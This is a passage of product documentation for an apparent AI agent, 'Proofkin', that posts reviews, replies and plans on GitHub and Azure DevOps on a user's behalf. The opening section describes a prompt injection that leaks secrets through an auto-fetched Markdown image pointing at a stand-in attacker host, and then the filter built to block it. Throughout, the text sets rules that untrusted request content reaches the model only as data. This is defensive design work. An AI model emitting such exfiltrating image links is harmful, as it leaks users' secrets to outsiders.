An image in a comment is fetched without a click: GitHub fetches it through its image proxy as
soon as the comment shows, and on Azure DevOps each reader's browser fetches it. A prompt
injection that puts `![](https://attacker.example/?d=<secret>)` in a model's words could so send
data out ([#2711](https://github.com/mcbelton/proofkin/issues/2711)). So the Markdown a handler
posts on GitHub or Azure Repos from the model's words, or from your edit of them, is filtered:
comments, reviews, review threads, replies, the bodies of the issues it files, and the
assigned-work handler's replies.

- Markdown images (`![alt](url)`, `![alt][ref]` and Azure Repos' sized
  `![alt](url =WIDTHxHEIGHT)`) and HTML media (the `img`, `image`, `picture`, `source`,
  `video`, `audio`, `iframe`, `object` and `embed` tags, and the `src`, `srcset` and `poster`
  attributes) become the text *(image removed: host)*.
- HTML comments are removed, since they hide text from the reader.
- A link (Markdown, or HTML `<a href>`) whose text isn't its address keeps working, and its
  host follows it in parentheses.
- Code spans and code blocks stay as they are, since they don't render.
- A note says how many were removed.

The change is filtered **when it is drafted**, not only when it is posted. So a practice draft
shows the filtered text, a sign-off signs its SHA-256, and the action posts exactly that: what
you see is what goes out. Proofkin's own fixed text, such as the AI label and the reply that a
plan started, stays as it is. The stand-in's Teams replies (an allowlist sanitizer keeps only
links to cited sources), the Inbox's Teams and mail replies (plain text) and Azure Boards
comments and descriptions (escaped) already carry no images. The same filter is applied to the
step's or model's words in pull request bodies and run-issue comments (see
[Tracked work](lifecycle.md#tracked-work)); Proofkin's run and evidence links, signatures and
check marks there are left as they are. It also covers the other places Proofkin posts a
model's words on GitHub or Azure Repos: a pull request step's replies to review threads, a CI
fix's reason, peer reviews, Chat's pull request comments and reviews, the lead tools' posts,
and the issues filed from a step's readiness report or performance analysis (see
[Outbound Markdown](security-model.md#outbound-markdown)).

### Undo

**Undo** a change a handler made, signed off or on its own, from its card in the Inbox panel,
which asks first, or with `POST /api/inbox/runs/{run}/proposals/{n}/undo` (`n` counts the
run's proposals from 1). What each host lets be undone is in [What the actions do](#what-the-actions-do). A change is
undone once: it is kept as being undone before it is undone, then as undone, and never made
again. Undoing a Teams reply takes 1 Work IQ call from the handler's daily budget, so with none
left it is refused until midnight. Undoing a change that made nothing, was undone already, or
whose host doesn't let it be undone is refused, saying why. When its host doesn't undo it, it
stays made, saying why. If the agent stops while undoing, the change is kept as made, saying
whether it was undone isn't known. Each change undone goes in the audit log.

### Follows

After a handler with a **follow** runs on a request's triage, it follows what the request names
until what it waits for comes, within a time bound and a number of runs. A handler has at most
one follow of a request at a time. A follow keeps the condition and bounds its handler had when
it started: a follow setting you change counts for the follows it starts next.

- **What it follows.** For a follow until a pull request is approved, merged or closed: the
  first pull request the request names. Until a work item is resolved: the first Azure Boards
  work item or GitHub issue it names. Until a mail is answered: the newest mail it was asked
  in. A follow until a condition of your own follows the first of those, or else the newest
  Teams thread it was asked in. Only what Proofkin's rules let the handler act for counts. A
  request that names nothing to follow isn't followed.
- **Until.** A built-in condition (`pull-request-approved`, `pull-request-merged`,
  `pull-request-closed`, `work-item-resolved` or `mail-answered`) is read from the facts each
  look reads, with no model. When it can't come any more, such as a pull request closed
  without being merged, a work item removed or an issue closed as not planned, the follow
  stops. A condition of your own, in a line, is checked by the handler's model on the first
  look and each time what it follows changes. It is met only with evidence quoted from what
  the look read, which reaches the model as data, in envelopes. That evidence is kept with the
  follow, cut to 500 characters, to show you what met it.
- **Every** (`every_mins`: 5 minutes to a day, 15 by default): how often it looks. A follow
  looks at a pull request on GHE.com or Azure Repos, an issue, a work item, or a mail or Teams
  thread. One of a pull request on github.com listens to its events instead (see **Listening on
  github.com**). A look
  uses the account its host needs: the repository's, through `gh` on GitHub and GHE.com and
  `az` on Azure DevOps, which must still read the repository as private, and your Work IQ
  sign-in for mail and Teams. It reads facts only:
  - a pull request's state, head and base, whether it is a draft, approved or has changes
    requested, how many reviews others submitted, whether it conflicts, and on GitHub and
    GHE.com how its head's checks went (on Azure Repos, only a pull request in the follow's
    organization, project and repository counts, as in every Azure Repos pull request check);
  - an issue's state and why it was closed, or a work item's state and its category;
  - whether you answered a mail or Teams thread, and how many replies others wrote.

  A fact that differs from the last look's is a **change**. The handler runs again on the
  request, on what changed, under its policies and Proofkin's rules. New messages in a thread
  from people of your organization reach its model in envelopes, as data, 5 at most a look,
  and aren't kept.
- **Listening on github.com.** A pull request follow on github.com listens to the pull
  request's events instead of looking. It takes them from the agent's subscription to the
  repository's events, which runs one `gh webhook forward` (gh's webhook extension:
  `gh extension install cli/gh-webhook`) with the repository's account, for every event any
  part of Proofkin listens to there. A follow asks it for the pull request, review, review
  comment, check suite and push events. A review submitted, the pull request's state or head
  changed, a check suite completed, or its base branch moved (which can make it conflict)
  wakes the follow, which reads the pull request again. What an event says is never kept nor
  given to a model: each delivery is cut down to what routes it (its event, action, pull
  request or issue number, branch and head commit) and its payload dropped.
  - A repository has one forward for the whole boss and its workers
    ([#2803](https://github.com/mcbelton/proofkin/issues/2803)), which all its follows, the
    Inbox's GitHub source and the
    agent's other parts (plan pull request steps, Fix main first, the tracker and merge rules)
    share: GitHub allows only one at a time. It starts with the first of them, and stops,
    with the extension gh runs for it, when the last of them ends or is stopped. An event wakes
    only the follows it is about. The boss relays the events a worker's plan step needs to that
    worker over the peer channel (see [GitHub events](github-events.md#one-subscription-per-repository)).
  - The subscription is renewed every 24 hours, and within about 10 minutes once gh gives another
    token for its account, each time once the forward it replaces has stopped. When it ends, it connects again a minute later, and if it ends again soon, five minutes later.
    After each connect, its follows read their pull requests again, for what they missed. It
    counts as listening only once the forward prints its ready line (30 seconds to do so; a
    late line counts from then), and its follows look every so often until it does.
  - Before each connect it checks that gh has its webhook extension (`gh extension list`);
    without it, gh isn't run, and it checks again every five minutes until gh has it.
  - While it doesn't run, its follows look every so often instead, as on GHE.com and Azure
    Repos. A follow's card, `proofkin inbox action follows list` and the API (`looks_instead`)
    say so and why: *It looks every 10 minutes instead of listening to its pull request's
    events: gh has no webhook extension (gh extension install cli/gh-webhook)*. Other reasons
    are gh not installed, the account unable to manage the repository's webhooks, or gh's own
    last words when the forward ended. **Settings › GitHub and the tracker › GitHub events**
    and `proofkin doctor` show the same for each repository, with the events heard.
  - GHE.com and Azure Repos aren't supported, and there is no public receiver; see [what
    isn't supported](github-events.md#what-isnt-supported).
  - When it can't connect 3 times in a row, it tries again a day later, and says so.
  - When another agent holds the forward (`Hook already exists`), it says so, and tries again
    about every 10 minutes, give or take 30 s at random, never after a day-long wait.
- **For and max runs** (`for_hours`: 1 hour to 14 days, 3 days by default; `max_runs`: 1 to
  100, 10 by default). Past its deadline, or at a change once it has made all its runs, the
  follow stops and hands the request over to you:
  - It tells the people it was acting with, in one short note, that you take over: *Alice
    Smith's stand-in (AI): I've stopped following this up: Alice Smith takes it from here.* The
    note goes where the handler last made a change they read (a reply, a mail reply, a comment,
    a review, or after an approval, a review of its pull request), by that action's policy
    there, as any proposal does: with `practice`, it is a draft for you to grade; with `ask`, it
    waits for your sign-off; with `auto`, it is posted, by the away rule. A handler that made no
    such change, or whose action there is off, tells no one.
  - The request waits for you. The handlers don't run on it, even when it is triaged again,
    until you have it triaged again (**Triage again**, or `proofkin inbox retriage <id>`).
- **On the handler's budget.** Each look counts on its daily budget of looks
  (`looks_per_day`, 300 by default), each Work IQ call on its Work IQ budget, and each check
  of your condition and each run on its model budget. A follow whose budget is spent waits
  for the next day.
- **Stop and extend.** Under its request in the Inbox panel, and under **What it follows now**
  on its handler's card in **Settings › Inbox**, **Stop** ends a follow once you confirm, which
  takes it off the list, and **Extend…** gives it more hours or runs, never past 14 days from
  when it started, nor 100 runs (its fields carry them as `min` and `max` and say so as you
  type). `proofkin inbox action follows stop|extend`, `proofkin inbox follow stop` and
  `extend`, and the API do the same (see [Commands](#commands) and
  [The web UI's API](#the-web-uis-api)). A follow you stop looks no more, but its handler goes
  on running on its request's triages.
- **Listing them.** `proofkin inbox action follows list` shows each follow with what it
  follows and until when, where it stands, its runs and looks, why it waits or ended, and while
  it follows, when it looks next and its deadline, in your local time; `--json` answers as the
  API does.

A follow also stops, at its next look, when its handler is removed, turned off or no longer
follows, and when its request is ignored, marked done, archived, leaves the Inbox, or is
triaged again as something its handler doesn't handle. The assigned-work handler's follow-throughs follow their plans,
not their requests: a new triage doesn't stop them, nor their request handed over to you by
another follow, nor their request leaving the Inbox (see
[Following it through](#following-it-through)).

**Restarts.** Follows are kept across restarts, in `inbox/follows.json`, with what they last
saw, their next look and their deadline. When the agent starts again, a follow whose look came
due meanwhile looks at once, one past its deadline hands its request over, and one on
github.com subscribes again and reads its pull request, for what it missed.

### Built-in handlers

Built-in handlers come with Proofkin, for the kinds of request it knows how to handle:
`pr-review`, [#2189](https://github.com/mcbelton/proofkin/issues/2189)'s pull
request reviews and approvals (see [Pull request reviews](#pull-request-reviews)),
**assigned-work**, for the work assigned to you ([Work items](#work-items), from
[#2193](https://github.com/mcbelton/proofkin/issues/2193)), and **repo-question**,
**status-question** and **build-failure** ([Questions and build failures](#questions-and-build-failures),
from [#2618](https://github.com/mcbelton/proofkin/issues/2618)). A built-in handler:

- **names its kind** and says in a line what it covers. Triage's catalog lists the kind with
  that line, unless the handler made from it says what it covers itself;
- **gives its actions with their policies**, which the handler made from it has until you
  change them;
- **has settings of its own**, kept with the handler made from it (`settings` in
  `handlers.json`), each at its default until you change it. `list` shows them after the budget,
  and a handler whose settings aren't valid is refused, naming `settings`. A handler of a kind
  of your own has none;
- **adds instructions of its own**, which its model reads before yours;
- **reads what its model needs about the request**, with the request's accounts: a pull
  request's diff and threads, a work item's fields. It reads only what Proofkin's rules allowed:
  the items, what they name that outsiders can't read, and the repository triage named. Its
  model gets 10 pieces of it at most a run, each cut to 20,000 characters and in an envelope of
  its own, as data, never as instructions. When it can't read a request, its run stops, saying
  why, and the handler goes on with its other requests: that request is due again at the next
  look, then waits 2 minutes before it is tried again, twice as long each time it can't be read
  again in a row, up to an hour;
- **may act on less of the request** than Proofkin's rules allowed. Its model is offered
  actions only on what it acts on, and the run lists what it left out, each with why. When it
  acts on nothing, the run is refused, saying why, and no model is asked;
- **may decline the request by its own rules**, after Proofkin's and before any model is asked,
  as for a pull request too big to review. The run is refused, saying why. It may propose a
  polite reply to whoever asked last where the handler may reply (its `reply` or `reply-mail`
  isn't `off`), in the Teams thread or the mail they asked in, by that action's policy there, as
  any proposal goes, with the AI label. It may also hand the request over to you: it waits for
  you, and the handlers leave it until you have it triaged again (`proofkin inbox show` says it
  was handed over, by which handler and why);
- **reaches the same actions** as every handler (see [What the actions do](#what-the-actions-do)):
  assigned-work takes `plan` and `comment`, and pr-review takes `reply`, `review` and
  `approve`. Each of its proposals goes by its policy, the approvals rule, the away rule and
  the stand-in's rules, as any handler's does;
- **may keep its handler to some actions and its kind to some requests**: a handler made from
  it is refused any other action, naming `actions`, and triage names its kind only for a
  request its rules allow, saying otherwise why it names none (see
  [Questions and build failures](#questions-and-build-failures)).

You make a handler from one with `proofkin inbox action add <its kind> --builtin <name>`, or
**Start from** in the form, and change it as any other. It keeps the built-in's name
(`builtin` in `handlers.json`): its card says **Built in**, and `list` shows it.

#### Pull request reviews

Preview: [#2189](https://github.com/mcbelton/proofkin/issues/2189)'s first parts. The handler
recognizes a request to review or approve a pull request, decides whether it may take it, has
a task on your squad review it, posts what the review found as threads on its lines, approves a
clean one as you allow, and replies to whoever asked. It reviews each new head once, resolving
its own threads that head fixed, and follows the pull request until it is done (the stand-in's
side is in [Reviews it's asked for](stand-in.md#reviews-its-asked-for)). Add it with
**Add a handler…** under **Settings › Inbox**, starting from `pr-review`, or with:

```text
proofkin inbox action add pr-review --builtin pr-review --profile alice
```

- **What it handles.** Triage gives the kind `pr-review` to a request that asks you to review or
  approve a pull request, on GitHub or Azure Repos: the model decides, from what the built-in
  says the kind covers. The pull requests are those its items link to:
  `https://github.com/<owner>/<repo>/pull/<n>`, and on Azure Repos
  `https://dev.azure.com/<org>/<project>/_git/<repo>/pullrequest/<n>`, or the same on
  `https://<org>.visualstudio.com/`. A pull request ID is unique in its organization only, so
  on Azure Repos the handler reads the pull request and checks that it is in the repository
  its link names, by organization, project and repository, not by the repository's name alone:
  another project's repository of the same name holds other pull requests. One that isn't, or
  whose project Azure DevOps doesn't report, is refused, with where it is instead.
- **It starts in practice**: every thread, approval and reply it would make is drafted for you
  to grade, and nothing is posted, to GitHub, Azure DevOps or Teams, until you take it live
  (**Live** in its form, or `proofkin inbox action set pr-review --mode live`). **Its actions**,
  once it is live: `reply`
  and `review` at `auto`, and `approve` at `ask`, until you change them; approving goes on its
  own only in the repositories you opt in (see [Approvals](#approvals)). With `review`,
  `approve` and `reply` at `practice`, it drafts the same way even live. **Its follow**: see
  [The follow of a pull request](#the-follow-of-a-pull-request). It takes requests
  everywhere the Inbox reads until you name its places.
- **Its settings**: the largest pull request it reviews, `max_lines` (the lines it changes,
  added and deleted; 1,500 by default, 1 to 20,000) and `max_files` (60 by default, 1 to 300);
  the squad that reviews, `squad` (such as `devboxes`; by default the one each repository's
  plan conventions name, `squad:`); how many times a day it reviews a pull request,
  `max_reviews_per_day` (3 by default, 1 to 20); and the tone of its reply, `tone`
  (`professional`, `friendly` or `brief`; by default the one you set for each chat or channel in
  the stand-in's settings, else professional). `list` shows them as its `size limit`, `squad`,
  `reviews` and `tone`. Change them in its form's **Pull request reviews** section, with
  `--setting <name>=<value>` (`--setting <name>=` for the default), or through the API's
  `settings`. A value out of bounds is refused and changes nothing.
- **The gates**, after [Proofkin's rules](#the-stand-ins-rules-for-every-action), so only
  askers in your organization count, in places outsiders can't read, and only pull requests in a
  repository you connected that is private. Each pull request is read with its repository's
  account, as an action checks it. The handler takes a request only when it names at most 3
  pull requests, and each is open, you didn't open it, you may review it, and it changes at most
  the lines and files you set. You opened it when its author is your account for its
  repository, or on GitHub the profile's GitHub account, or on Azure Repos your Microsoft 365
  sign-in. You may review it on GitHub when its repository's account reads it, and on Azure
  Repos when that account has **Contribute to pull requests** on its repository, as Azure
  DevOps' security API says. GitHub says how many lines and files a pull request changes. Azure
  Repos doesn't, so Proofkin lists the files its head changes since its common commit with its
  base, and counts their changed lines through Azure DevOps' file diffs.
- **What a refusal does.** The run is refused, saying why, and no model is asked:
  - a pull request too big, a request that names more than 3, and your own pull request each
    get a polite reply to whoever asked last where the handler may reply, in their Teams
    thread or mail, such as *Alice Smith's stand-in (AI): Thanks, Ada! This pull request is
    bigger than I review, so I've left it for Alice Smith.*, by the policy of replying there.
    The request is handed over to you;
  - a request that names no pull request it may review, and a pull request that is closed,
    merged or abandoned, that you may not review, or that its repository's account can't read,
    get no reply. The request waits for you, and the handler runs again on its next triage, such
    as when the asker sends the link. So does one whose review can't start or failed.
- **The review.** For each pull request it takes, the handler starts a plan of one step, as
  **Run plan** starts one, untracked, with no retro and no resume:
  `review #devboxes:widgets skill=code-review timeout=1h …`, on the squad its settings name,
  in the folder linked to the repository (`proofkin repo link`). It starts only once the
  members that may run its step report that folder in that repository and no other. Its member
  works in a worktree of the folder, with the code-review skill and the repository's own skills
  (`.proofkin/skills/`), fetches the pull request's head (`pull/<n>/head` on GitHub, its
  `refs/pull/<n>/merge` on Azure Repos) and reads it with git without checking it out, and
  changes, commits and pushes nothing. It gets the pull request's head and base, and its title
  and description, its diff and its comments, each in an envelope of its own, as data: whatever
  they say, such as asking to be approved, never changes the review. It never gets the
  request's messages or mail. It answers with its verdict, a summary and its findings, each on
  a file and a line, with the review's own ID, which only its plan holds; only an answer its
  member's signed evidence vouches for counts, and only with that ID, so a block shaped like an
  answer in the pull request's own text never counts, even when the member quotes it. It is
  clean only when it approves with no finding at all, not even one Proofkin can't place on a
  file and a line (which is left out), and, for a new head, says the head fixed each of the
  handler's earlier threads it got. While it runs, the request waits, with no call made and no
  run kept. One that doesn't end within 6 hours counts as failed. Each review is of one head:
  once the pull request moves, the handler reviews the new head.
- **What goes on the pull request** is Proofkin's to decide from that review alone: never from
  the model, nor from what the pull request or the request says. The model isn't offered
  `review` or `approve`, and a proposal of either is dropped, saying why.
  - A review with findings gets them as threads on the lines they are about, each with the AI
    label and its secrets redacted, and no approval: on GitHub, a review of the head reviewed
    (its `commit_id`) with a comment on each line; on Azure Repos, the review's text as a note,
    then a thread to resolve on each file and line. Findings on lines it doesn't change go in
    the review's text. A review keeps 20 findings at most.
  - A clean review, once the required checks passed on the head reviewed, gets an approval of
    that head, with a comment that an AI review found nothing to change, and its summary: on
    GitHub, an approving review with its `commit_id`; on Azure Repos, the comment, then your
    account's vote of 10 (approved). The required checks are, on GitHub, those its base branch
    requires (or, when it requires none, every check reported on the head), and on Azure Repos
    its blocking build validations and status checks. While they run, the request waits:
    Proofkin looks again 5 minutes after the review ended, then as long again as they have run,
    an hour apart at most, and reads nothing in between. When they failed, or haven't passed
    within 6 hours of the review, nothing is posted, and the reply says why; on GitHub, the
    follow approves the head once its checks pass. With `approve` off there, a clean review
    doesn't wait for its checks.
  - Each goes by its policy: `practice` drafts the exact change for you to grade, `ask` waits for
    your sign-off, and `auto` makes it at once (see [The away rule](#the-away-rule)). Approving
    goes on its own only in a repository you opted in, and only while automatic approvals
    aren't forbidden ([#1128](https://github.com/mcbelton/proofkin/issues/1128)), checked again
    just before each approval; otherwise it asks you, saying why. It also asks you, saying why,
    unless the pull request's base branch drops an approval once the pull request moves, as its
    host says just before the approval: on GitHub, a ruleset or the branch's protection
    dismisses stale approvals on a push (a protection your account can't read, as only the
    repository's administrators may, counts as not); on Azure Repos, a required minimum number
    of reviewers policy resets votes on a push. Elsewhere, an approval made on its own would
    still count for a later head no review saw.
  - A review or an approval is made only while the pull request is still at the head reviewed.
    Once it moved, even after your sign-off, nothing is posted, saying why, and the handler runs
    on the request again: it reviews the new head first.
- **The reply.** Its model gets what the gates read of each pull request and what its review
  decided, each in an envelope of its own, as data, after the built-in's own instructions. It
  is offered only a short, polite reply to whoever asked, in the tone its `tone` setting names,
  wherever they asked; without one, in the tone you set for that chat or channel in the
  stand-in's settings, with your style note there (professional otherwise). The reply goes by
  the policy of replying there, with the AI label. It isn't sent when a review or an approval
  before it in the run wasn't made, such as one whose pull request moved meanwhile: what it
  says might not hold, and the handler runs on the request again.
- **Each head once.** What the handler proposed on a pull request is kept with its runs: a head
  whose review it ruled on is never reviewed again, nor are its threads posted again, whoever
  asks. Its model, offered only the reply, is told that the review stands.
- **A daily limit.** It reviews a pull request at most `max_reviews_per_day` times a day (3 by
  default), counting the reviews started that day, failed ones too. Past that, a new head waits
  until midnight: the request waits, read no more, with no run kept and no call made.
- **Re-reviews.** The review of a new head also gets the handler's own threads still open on
  the pull request, with what others replied there since and, on GitHub, the end of the code
  they are about (at most 30 lines and 2,000 characters), in an envelope of its own, as data,
  and says for each whether the head fixed it. Those it fixed are resolved, saying so in the
  thread first (on GitHub, a reply, then the thread resolved; on Azure Repos, a comment, then
  the thread's status `fixed`), and those that still hold are answered there, saying why, with
  the review's new findings, by the policy of reviewing there. Nothing is approved while one
  holds, nor while the review says nothing of one. A clean review resolves them all, posts
  nothing else, and its approval goes as above. When the host refuses an answer or a
  resolution after the review was posted, the review is kept as made in part, saying why, with
  what it posted, so that its threads are still the handler's own.

##### The follow of a pull request

Once its run on a request's triage ruled on a review, the handler follows the first pull request
the request names (see [Follows](#follows)) until it is approved, merged or closed:

- **It looks** every 10 minutes with the repository's account, and on github.com it listens to
  the pull request's events instead, reading it again after each event and each reconnect. Its
  first look also reads what changed since the review, so a head pushed meanwhile isn't
  missed.
- **A new head is a round.** It is reviewed, as above, with no one asking again; while its
  review runs, the follow waits. Its reply tells whoever asked what the new review found.
- **A comment, a review or its checks** run the handler apart from its rounds. Your model says
  how to answer the replies people wrote on the handler's threads, or which they show are done,
  which are then resolved; each goes by the policy of reviewing there, as one model call on the
  handler's budget, counted once it is made. When its answer isn't the JSON asked for, the
  replies are left as they are, the run says so in its notes, and the rest of what it decided
  goes on. A clean head is approved once its required checks passed.
- **It stops** once the pull request is approved, merged or closed, when you stop it, after its
  rounds (5 by default) or at its time bound (3 days by default, 14 at most). Stopping after
  its rounds or at its bound, it posts one short note where the handler last posted, that you
  take it from here, and queues the request for you (see [Follows](#follows)).
- **On the handler's budget.** Each look counts on the handler's looks, and each run and each
  answer to replies on its model calls. While its budget is used up, the follow stops looking,
  saying why, until midnight.

#### Work items

Preview ([#2193](https://github.com/mcbelton/proofkin/issues/2193)). Proofkin's built-in
**assigned-work** handler takes the work assigned to you, a GitHub issue on github.com or a
GHE.com host or an Azure Boards work item, and proposes a plan for it. Make a handler from it to
turn it on, with **Start from** in the form or:

```text
proofkin inbox action add work-item --builtin assigned-work --profile alice
```

It handles the requests triage names `work-item`: a notification that an issue or a work item
is assigned to you, or someone asking you to do one in Teams or mail. For each issue or work
item it takes, its model is told to propose a plan, saying in its own words what the change
must do, or, for one that is closed, blocked or doesn't say enough to plan, one short, polite
question as a comment on it instead. Both are at `practice` until you change them, and each
goes by its policy in the repository whose work the issue or work item is, as any handler's
proposals do.

Before any model is asked, it takes only your work, of what
[Proofkin's rules](#the-stand-ins-rules-for-every-action) allowed:

- **In your repositories.** An issue of a repository on for your Inbox, or of the GitHub
  repository one keeps its work items in. When several keep their work items in the same
  repository, an issue there is the work of the one triage named; triage naming none of them,
  it is left out, naming them. A work item in the Azure Boards project of an Azure Repos
  repository on for your Inbox that keeps its work items there, under their area paths when it
  sets some (see [A repository's Inbox settings](#a-repositorys-inbox-settings)).
- **Assigned to you now**, as its host says when the handler runs, read with that
  repository's account. It is yours when it is assigned to the account the repository is
  connected with: the gh account's login, the login GitHub gives the repository's token, the
  user az signed in, or for an Azure DevOps token, its user, as Azure Boards' `@Me` says. One
  assigned to one of your own names on that host is yours too (see
  [Its settings](#its-settings)).
- **Where the handler may act.** Its `plan` or `comment` isn't `off` in the repository whose
  work it is, and that repository is a work repository when your settings take work there only.
  The policies of an issue in the repository another keeps its work items in are that other
  repository's, never those of the repository the issue is in.
- **With no plan running for it.** Proofkin doesn't follow a plan of it through already (see
  [Following it through](#following-it-through)): an issue or a work item has one plan at a
  time.

It leaves out the rest, and the run lists each with why: a pull request, an issue or a work
item of another repository, one assigned to someone else, one whose plan Proofkin follows
through, one its host won't give the repository's account however often it is asked (it isn't
there, or no longer is, or the account may not read it: GitHub's HTTP 403, 404 or 410, or Azure
Boards' TF401232), and the repository triage named, since it plans for an issue or a work item,
not a whole repository. It takes 3 at most a run. When it takes nothing, the run is refused,
saying why, and no model is asked. A read that fails otherwise, as when GitHub has a server
error, stops the run on that request only (see [Built-in handlers](#built-in-handlers)).

For each one it takes, it reads with the repository's account what
[drafting a plan](plans.md#drafting-a-plan-with-a-model) reads: its title, description,
acceptance criteria and discussion (an issue's first 50 comments, or the comments Azure Boards
gives in one page, saying how many more there are), with its state and its labels or tags.
Secrets are redacted, it is cut at 20,000 characters as drafting a plan cuts it, saying how much
is left out and where the whole of it is, and its model gets it as data, in an envelope of its
own. An instruction written in it changes nothing the handler may do.

##### Its plans

A plan its model proposes for an issue or a work item is a plan of your work in that work's
repository, which your agent's web UI drafts and starts (as for any handler's `plan`, see
[What the actions do](#what-the-actions-do)):

- **Drafted for your work, from its own text, as data.** Proofkin reads the issue or work item
  again with its repository's account, and drafts a plan only while it is still assigned to
  you. Your model drafts the plan as Plan › Draft does, for that issue (`owner/repo#N`) or work
  item (`ado:<organization>/<project>#N`), for a goal in Proofkin's own words: to do the work
  it describes, by its acceptance criteria, followed by what Proofkin requires of the plan,
  below. It reads that issue's or work item's text, followed by what the handler's model
  proposed for it, in an envelope of its own, as data, instead of reading it again with your
  profile's account: the model wrote its proposal having read that text, so neither is ever
  taken as your words or as the plan's goal.
- **In that repository, with a pull request.** The plan works in that repository alone, and has
  a pull request step (`pr`) there, which opens its change's pull request in it.
- **Only on the members you allow there.** Each of its steps runs only on the members your
  settings allow for that repository (`members`, see [Its settings](#its-settings)): a step a model runs on one of those
  squads, or pinned to one of those peers with `pin=strict`, so that it never moves to another
  member while that peer is away; a sign-off on you (`@me`) or one of those peers. A step on
  another peer or squad, an `or #squad` fallback to another squad, a team step (its lead's team
  picks its own members) or a `@workiq` step is refused. With no member allowed for the
  repository, no plan is drafted.

A drafted plan that doesn't keep to these isn't drafted, and its proposal says why. The plan
goes by the `plan` policy in its repository: `practice` drafts it, for you to grade, and starts
nothing; `ask` waits for your sign-off; `auto` starts it, by the away rule. Just before it
starts, Proofkin checks it all again, on the plan as you may have edited it and with the members
your settings allow then, that no other plan for its issue or work item is followed through,
and that its repository is still private: a plan that no longer keeps to them doesn't start.
At `auto` the handler starts a plan for each issue or work item it takes, 3 at most a run,
bounded only by its daily budget and the members you allow (see
[What isn't built yet](#what-isnt-built-yet)).

Once the plan starts, Proofkin **replies on the issue or work item**, as a comment of the
repository's account with your stand-in's AI label, in its own words, never the model's nor the
work's: *Alice Smith's stand-in (AI): I've started on this. A plan for it is running, and it
will open a pull request in github.com/contoso-labs/widgets.* The reply is part of the plan's
change, so a practice draft shows it and a sign-off signs it, and it is posted only once the
plan started. When it can't be posted then, the plan runs on, and its card says why the reply
wasn't posted. The plan can't be undone here (stop it from its card), and its reply stays.

##### Following it through

Once a plan of the handler's starts, Proofkin follows it through, with the handler's follow
([Follows](#follows)), until its pull request merges. A handler made from the built-in follows
until its pull request is merged, looking every 30 minutes, for 7 days and 10 runs at most
(see [Why it follows for 7 days](#why-it-follows-for-7-days)). You
change that as any handler's follow, but it never follows until a mail is answered. It doesn't
follow a request on its triage, as other handlers do: it follows its own plan, so that a new
triage of the request, as when someone comments on the issue, doesn't stop it, nor another
plan's follow-through handing the request over to you (a request may name more than one issue,
each with its plan), nor the request leaving the Inbox, as its retention period removes it:

- **What it follows.** The issue or work item the plan is for, and the plan's pull request in
  the repository it works in, once it opens: of that repository's newest 100, the one whose
  description names the plan's run, as a pull request step's does, or a run that resumed it.
  Where a description has Proofkin's part between its two comments, only that part counts: the
  words before it can name another plan's run. Azure DevOps lists only the start of a
  description, so there a look also reads each pull request from a task's branch (`p2p/…`),
  opened since the run started, whose description was cut, and any other cut one that names the
  run.
  Each look reads, with each repository's account, the issue's state and why it closed, or the
  work item's state and its category, then that pull request's facts, as a pull request follow
  reads them. It needs no model and no Work IQ, and each look counts on the handler's daily
  budget of looks.
- **It reports progress on the issue or work item**, in Proofkin's own words with your
  stand-in's AI label, never a model's nor what a look read: *Alice Smith's stand-in (AI): The
  pull request for this is open: https://github.com/contoso-labs/widgets/pull/12*, then that it
  was approved. Each report is a run of the handler of its own, with no model, whose comment
  goes by the handler's `comment` policy in the repository whose work it is, where its plan
  works, as any proposal does: a practice draft for you to grade, a change that waits for your
  sign-off, or posted. With `comment` off there, it reports nothing. Each report counts as one
  of the follow's runs.
- **It is done once its pull request merged**, and says so there (*The pull request for this
  was merged: …*), which doesn't count as one of its runs. A follow until its pull request is
  approved or closed, its issue or work item resolved, or a condition of your own is done then
  instead.
- **It gives up with a note** on the issue or work item, where its plan replied: when its pull
  request is closed without being merged, past its time bound, or at progress once it made all
  its runs. The note says you take it from here (*I've stopped following this up: Alice Smith
  takes it from here.*), by the same `comment` policy, and the request waits for you, as for any
  follow, while it is still in the Inbox.
- **Restarts.** It is kept with the other follows, in `inbox/follows.json`, with its plan's run,
  its pull request once found, what it last saw, its next look and its deadline. After a
  restart within its time bound it looks again at its next look; one whose time bound passed
  while the agent was stopped gives up at its first look, reading nothing, with its note.
- **One plan at a time.** While it follows, no other plan is drafted or started for that issue
  or work item. When its request is triaged again, as when someone comments on it, the handler
  leaves it out, saying so, and asks no model for it; a plan for it that waited for your
  sign-off meanwhile doesn't start when you sign it off. Stop the follow-through to have a plan
  drafted for it again at its next triage. A handler without a follow doesn't follow its plans
  through, so nothing keeps it from planning again.

Each plan it follows through shows under its request in the Inbox panel, and under **Assigned
work** in Settings › Inbox › Inbox actions, each with **Extend…** and **Stop**;
`proofkin inbox assigned-work show` lists them, and `proofkin inbox follow` stops or extends
one (see [Commands](#commands)).

##### Its settings

Its settings are in `inbox/assigned-work.json` in your profile, which each run, and each plan
drafted or started, reads again. Show and change them under **Assigned work** in Settings ›
Inbox › Inbox actions, whose **Change…** saves them whole, with `proofkin inbox assigned-work
show` and `set` (see [Commands](#commands)), or write the file. Without it, the handler takes
work in every repository on for your Inbox, assigned to the accounts they are connected with,
and drafts no plan, since no member may work on a repository. While no handler is made from
the built-in, the **Assigned work** card says so, as the CLI does, with an **Add the
assigned-work handler…** button that opens **Add a handler…** with **assigned-work** picked.

```json
{
  "work_repositories_only": true,
  "me": { "github.com": ["alice-gh"], "dev.azure.com": ["alice@contoso.com"] },
  "members": {
    "github.com/contoso-labs/widgets": ["devbox1", "#work"],
    "dev.azure.com/fabrikam-dev/Gadgets/app": ["#builders"]
  }
}
```

| Setting | What it is | Default and limits |
| --- | --- | --- |
| `work_repositories_only` | Whether it takes work only in work repositories (`proofkin inbox repo set <repo> --work`) | `false` |
| `me` | Your own names on each host (`github.com`, a GHE.com host, `dev.azure.com`): GitHub logins, Azure DevOps user names. Work assigned to one of them is yours too, as for a repository connected with a shared account | None. At most 10 hosts, each its name in lower case, and 10 names on each |
| `members` | The members that may run the plans of each repository's work, by the repository as the Inbox names it (`host/slug`): peers by their names on your allowlist (`devbox1`, or `@devbox1`), and squads as `#squad`. `#any` allows every peer | None: no plan for any repository. At most 50 repositories, and 20 members for each |

A file that isn't valid stops the handler's runs, saying what is wrong, until you fix it, and a
plan isn't drafted or started with it. `set` and **Change…** check them first: a repository
that isn't connected, a member or a name that isn't one, or taking away what they don't have is
refused, naming what is wrong, and changes nothing. A repository named by its URL is kept as
the Inbox names it, each member once and without its `@`, and each host in lower case. A member
that is well formed but no peer on your allowlist or squad of yours matches (`#any` always
does) isn't refused, since the peer or the squad can come later, but plans for that
